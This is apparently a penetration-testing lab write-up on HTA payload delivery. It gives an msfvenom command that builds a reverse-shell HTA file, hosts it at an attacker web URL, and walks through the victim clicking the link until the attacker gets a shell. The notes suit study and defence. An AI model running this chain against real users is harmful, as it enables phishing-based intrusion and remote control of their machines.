# Payload Generation & HTA Delivery

> **Lab Purpose:** Demonstrate how an HTA payload can be generated, hosted on a web server, and executed to establish a reverse shell in a controlled and authorized lab environment.

---

# 📌 Quick Summary

Generate a malicious **`.hta`** file using **`msfvenom`**, host it on a web server, then send the download link to the target. When the target opens the file, **`mshta.exe`** executes the embedded PowerShell payload, which initiates a reverse shell connection back to the attacker's listener.

---

# 1. What is an HTA File?

**HTA (HTML Application)** is a Windows application format (`.hta`) that executes with **full user privileges** instead of running inside a browser sandbox.

Unlike a normal HTML page, an HTA file is executed by **`mshta.exe`**, a legitimate Windows binary that can run scripting languages such as:

- VBScript
- JScript
- PowerShell

Because it executes as a local application, it has access to the same permissions as the currently logged-in user.

---

## HTA Characteristics

| Feature | Details |
|----------|----------|
| **Extension** | `.hta` |
| **Executed by** | `mshta.exe` |
| **Included with** | Microsoft Windows |
| **Security Model** | Full Trust (No Browser Sandbox) |
| **Supported Scripts** | VBScript, JScript, PowerShell |
| **Available On** | Windows 10 / Windows 11 |

> **Why does this matter?**
>
> A normal **`.html`** file is restricted by the browser's security sandbox, whereas an **`.hta`** file is treated as a native Windows application and can execute commands directly on the system.

---

# 2. Generate the HTA Payload

```bash
sudo msfvenom -p windows/shell_reverse_tcp \
LHOST=<attacker-ip> \
LPORT=<attacker-listener-port> \
-f hta-psh \
-o /var/www/html/file.hta
```

---

## Command Breakdown

| Option | Description |
|---------|-------------|
| `-p windows/shell_reverse_tcp` | Generates a Windows Reverse TCP shell payload |
| `LHOST` | The attacker's IP address (callback destination) |
| `LPORT` | The listening port on the attacker's machine |
| `-f hta-psh` | Outputs the payload as an HTA file containing an embedded PowerShell script |
| `-o /var/www/html/file.hta` | Saves the generated payload into the web server's document root |

---

## What Happens?

The generated HTA file contains an embedded **PowerShell** script.

When the victim executes the file:

```text
mshta.exe
      │
      ▼
Embedded PowerShell
      │
      ▼
Reverse TCP Connection
      │
      ▼
Attacker Listener
```

As soon as the connection is established, the attacker receives a reverse shell.

---

# 3. Hosting the Payload

Since the HTA file is stored inside the web server's root directory:

```text
/var/www/html/file.hta
```

it becomes accessible through:

```text
http://<attacker-ip>/file.hta
```

This URL is sent to the victim as the delivery method.

---

# 4. Victim Execution Process

Once the victim accesses the link:

1. The victim clicks the URL.
2. The browser downloads (or opens) the **`.hta`** file.
3. Windows may display a security warning.
4. If the user allows execution, **`mshta.exe`** launches the file.
5. The embedded PowerShell payload starts.
6. A reverse TCP connection is created.
7. The attacker receives an interactive shell.

---

# 5. Why Can Microsoft Edge Deliver HTA Files?

Modern versions of **Microsoft Edge** can still be used as the delivery mechanism for HTA files.

Although **Internet Explorer** has been retired, Windows still includes:

- **`mshta.exe`**
- The **MSHTML (Trident)** rendering engine

Therefore, the execution chain remains functional on modern Windows systems.

The browser's role is only to **download or launch** the file.

The actual execution is performed by:

```text
mshta.exe
```

Recent malware campaigns (such as **DRILLAPP**) have demonstrated that HTA-based execution remains viable on current Windows versions.

---

# 6. Attack Flow

```text
                     HTA Delivery Attack Flow

┌───────────────────┐                     ┌────────────────────┐
│     Attacker      │                     │       Victim       │
└─────────┬─────────┘                     └─────────┬──────────┘
          │                                         │
          │ Generate file.hta                       │
          │                                         │
          │ Host on Web Server                      │
          │                                         │
          ├────────────── HTTP Link ───────────────►│
          │                                         │
          │                                         │ Click Link
          │                                         ▼
          │                                  Download/Open HTA
          │                                         │
          │                                         ▼
          │                                  mshta.exe Executes
          │                                         │
          │                                         ▼
          │                                Embedded PowerShell
          │                                         │
          │◄──────────── Reverse TCP ───────────────┤
          │                                         │
          ▼                                         ▼
   Interactive Shell                      PowerShell Running
```

---

# Key Takeaways

- HTA (**HTML Application**) is executed by **`mshta.exe`**, not by the web browser.
- HTA files execute with the **current user's privileges**.
- **`msfvenom`** can generate HTA payloads that wrap PowerShell reverse shells.
- Hosting the payload on a web server allows delivery through a simple HTTP link.
- Once executed, the payload connects back to the attacker's listener, creating a reverse shell.
- Despite Internet Explorer's retirement, **HTA execution is still supported on modern Windows systems**.
